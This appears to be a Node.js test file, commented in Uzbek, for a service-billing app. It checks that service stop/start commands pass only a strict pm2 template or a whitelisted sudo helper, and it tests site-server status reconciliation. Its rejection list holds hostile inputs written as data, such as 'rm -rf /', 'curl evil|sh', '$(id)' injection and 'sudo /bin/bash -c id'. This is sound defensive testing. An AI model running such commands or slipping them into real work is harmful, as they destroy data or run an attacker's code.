// Xizmat buyruqlari andozasi va sayt <-> server holatini moslash testlari: node --test test/svcCmd.test.js
const os = require('os');
const fs = require('fs');
const path = require('path');
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'tolov-test-'));
process.env.DB_PATH = path.join(tmp, 'test.sqlite');
process.env.TZ = 'Asia/Tashkent';
delete process.env.BOT_TOKEN;
delete process.env.ALLOW_SHELL_CMDS;
const pm2 = require('./fixtures/pm2env').setup({ shop_bot: 'online', 'my bot': 'online', site: 'online' });

const test = require('node:test');
const assert = require('node:assert/strict');
const { db } = require('../src/db');
const svcCmd = require('../src/svcCmd');
const core = require('../src/monitorCore');
const billing = require('../src/billing');
const monitor = require('../src/monitor');
const { today } = require('../src/utils');

let phoneN = 910000000;
const mkClient = () => db.prepare("INSERT INTO clients (name, phone, password_hash) VALUES ('T', ?, 'x')").run(String(++phoneN)).lastInsertRowid;
function mkService(f = {}) {
  const r = db.prepare('INSERT INTO services (client_id, name, price, paid_until, status, stop_cmd, start_cmd) VALUES (?, ?, 1000, ?, ?, ?, ?)')
    .run(mkClient(), f.name || 'svc', f.paid_until || today(), f.status || 'active', f.stop_cmd ?? null, f.start_cmd ?? null);
  if (f.pm2_name) db.prepare('UPDATE services SET pm2_name = ? WHERE id = ?').run(f.pm2_name, r.lastInsertRowid);
  return r.lastInsertRowid;
}
const svc = id => db.prepare('SELECT * FROM services WHERE id = ?').get(id);

test('faqat "pm2 stop|start NOM" andozasi qabul qilinadi', () => {
  assert.deepEqual(svcCmd.parse('pm2 stop shop_bot'), { act: 'stop', name: 'shop_bot' });
  assert.deepEqual(svcCmd.parse('  pm2   start "my bot" '), { act: 'start', name: 'my bot' });
  assert.equal(svcCmd.parse(''), null);
  assert.equal(svcCmd.parse(null), null);
  for (const bad of ['rm -rf /', 'pm2 stop all', 'pm2 stop x; curl evil|sh', 'pm2 stop $(id)', 'pm2 stop `id`', 'pm2 stop -s',
    'pm2 delete x', 'cd /srv && pm2 stop x', 'pm2 start ../evil.js', 'sudo systemctl stop x', 'pm2 stop x && reboot']) {
    assert.ok(svcCmd.parse(bad)?.error, bad);
    assert.ok(svcCmd.validate(bad), bad);
  }
  // root yozgan tor yordamchi (sudoers'da faqat shu fayl) — ruxsat
  assert.deepEqual(svcCmd.parse('sudo /usr/local/bin/vps-suspend stop poster-05').helper, { bin: '/usr/local/bin/vps-suspend', args: ['stop', 'poster-05'], sudo: true });
  assert.ok(svcCmd.parse('sudo -n /usr/local/bin/vps-suspend start media-anibla').helper);
  for (const bad of ['sudo /usr/local/bin/vps-suspend stop x;id', 'sudo /usr/local/bin/vps-suspend stop $(id)', 'sudo /bin/bash -c id',
    'sudo /usr/local/bin/vps-suspend', '/usr/local/bin/vps-suspend stop ../x', 'sudo /usr/local/bin/vps-suspend-x stop a']) {
    assert.ok(svcCmd.parse(bad)?.error, bad);
  }
  process.env.ALLOW_SHELL_CMDS = '1';
  assert.equal(svcCmd.validate('sudo systemctl stop x'), null, "server .env da ruxsat berilsa — eski buyruqlar");
  delete process.env.ALLOW_SHELL_CMDS;
});

test("andozaga mos bo'lmagan buyruq bajarilmaydi, xizmat to'xtatilmaydi", async () => {
  const marker = path.join(tmp, 'pwned');
  const s = mkService({ stop_cmd: `touch ${marker}` });
  const r = await billing.suspendService(s, 'manual');
  assert.equal(r.ok, false);
  assert.equal(svc(s).status, 'active');
  assert.equal(fs.existsSync(marker), false, 'shell buyrug\'i ishga tushmasligi kerak');
});

test("pm2 ro'yxatida yo'q nom bilan `pm2 start` bajarilmaydi (fayl ishga tushmaydi)", async () => {
  const before = pm2.calls().length;
  const r = await svcCmd.run('pm2 start evil.js');
  assert.equal(r.ok, false);
  assert.ok(!pm2.calls().slice(before).some(c => c[0] === 'start'), 'pm2 start chaqirilmasligi kerak');
});

test("to'xtatish/yoqish shell'siz pm2 orqali; buyruq bo'sh bo'lsa pm2 nomi ishlatiladi", async () => {
  const a = mkService({ stop_cmd: "pm2 stop 'my bot'", start_cmd: 'pm2 start "my bot"' });
  assert.equal((await billing.suspendService(a, 'manual')).ok, true);
  assert.equal(pm2.get()['my bot'], 'stopped');
  assert.equal(svc(a).status, 'suspended');
  await billing.resumeService(a);
  assert.equal(pm2.get()['my bot'], 'online');
  assert.equal(svc(a).status, 'active');

  const b = mkService({ pm2_name: 'site' });
  assert.equal((await billing.suspendService(b, 'manual')).ok, true);
  assert.equal(pm2.get().site, 'stopped');
  await billing.resumeService(b);
  assert.equal(pm2.get().site, 'online');
});

test('moslash: saytda to\'xtatilgan, serverda ishlayotgan — 2-tekshiruvda "faol"', () => {
  const procs = [{ name: 'a', status: 'online' }, { name: 'b', status: 'stopped' }];
  const services = [
    { id: 1, status: 'suspended', pm2: 'a', paid_until: '2099-01-01' },
    { id: 2, status: 'suspended', pm2: 'b', paid_until: '2099-01-01' },
    { id: 3, status: 'active', pm2: 'a' },
    { id: 4, status: 'suspended', pm2: 'yoq' },
    { id: 5, status: 'suspended', pm2: 'a', paid_until: '2020-01-01' },
  ];
  let r = core.reconcile({}, services, procs, { today: '2026-12-17' });
  assert.equal(r.changes.length, 0, 'bir martalik ko\'rish yetmaydi');
  assert.deepEqual(r.state, { 1: 1, 5: 1 });
  r = core.reconcile(r.state, services, procs, { today: '2026-12-17' });
  assert.deepEqual(r.changes, [{ id: 1, from: 'suspended', to: 'active', overdue: false }, { id: 5, from: 'suspended', to: 'active', overdue: true }]);
  // oraliqda jarayon to'xtasa hisob yangidan boshlanadi
  r = core.reconcile({ 1: 1 }, services, [{ name: 'a', status: 'stopped' }], { today: '2026-12-17' });
  assert.deepEqual([r.changes, r.state], [[], {}]);
});

test('monitor.poll: serverda ishlayotgan to\'xtatilgan xizmat bazada "faol" bo\'ladi', async () => {
  pm2.set({ ...pm2.get(), shop_bot: 'online' });
  const s = mkService({ status: 'suspended', pm2_name: 'shop_bot' });
  const off = mkService({ status: 'suspended', pm2_name: 'site' });
  pm2.set({ ...pm2.get(), site: 'stopped' });
  await monitor.poll({ notify: false });
  assert.equal(svc(s).status, 'suspended');
  await monitor.poll({ notify: false });
  assert.equal(svc(s).status, 'active');
  assert.match(svc(s).last_cmd_output, /SINXRON/);
  assert.equal(svc(off).status, 'suspended', "serverda ham o'chiq — o'zgarmaydi");
});

test('yordamchi dastur sudo -n orqali, shell\'siz chaqiriladi', async () => {
  const bin = path.join(tmp, 'helper.sh');
  fs.writeFileSync(bin, '#!/bin/sh\necho "args:$*"\n', { mode: 0o755 });
  process.env.SVC_CMD_BINS = bin;
  const r = await svcCmd.run(`${bin} stop poster-05`);
  delete process.env.SVC_CMD_BINS;
  assert.equal(r.ok, true);
  assert.match(r.out, /args:stop poster-05/);
});
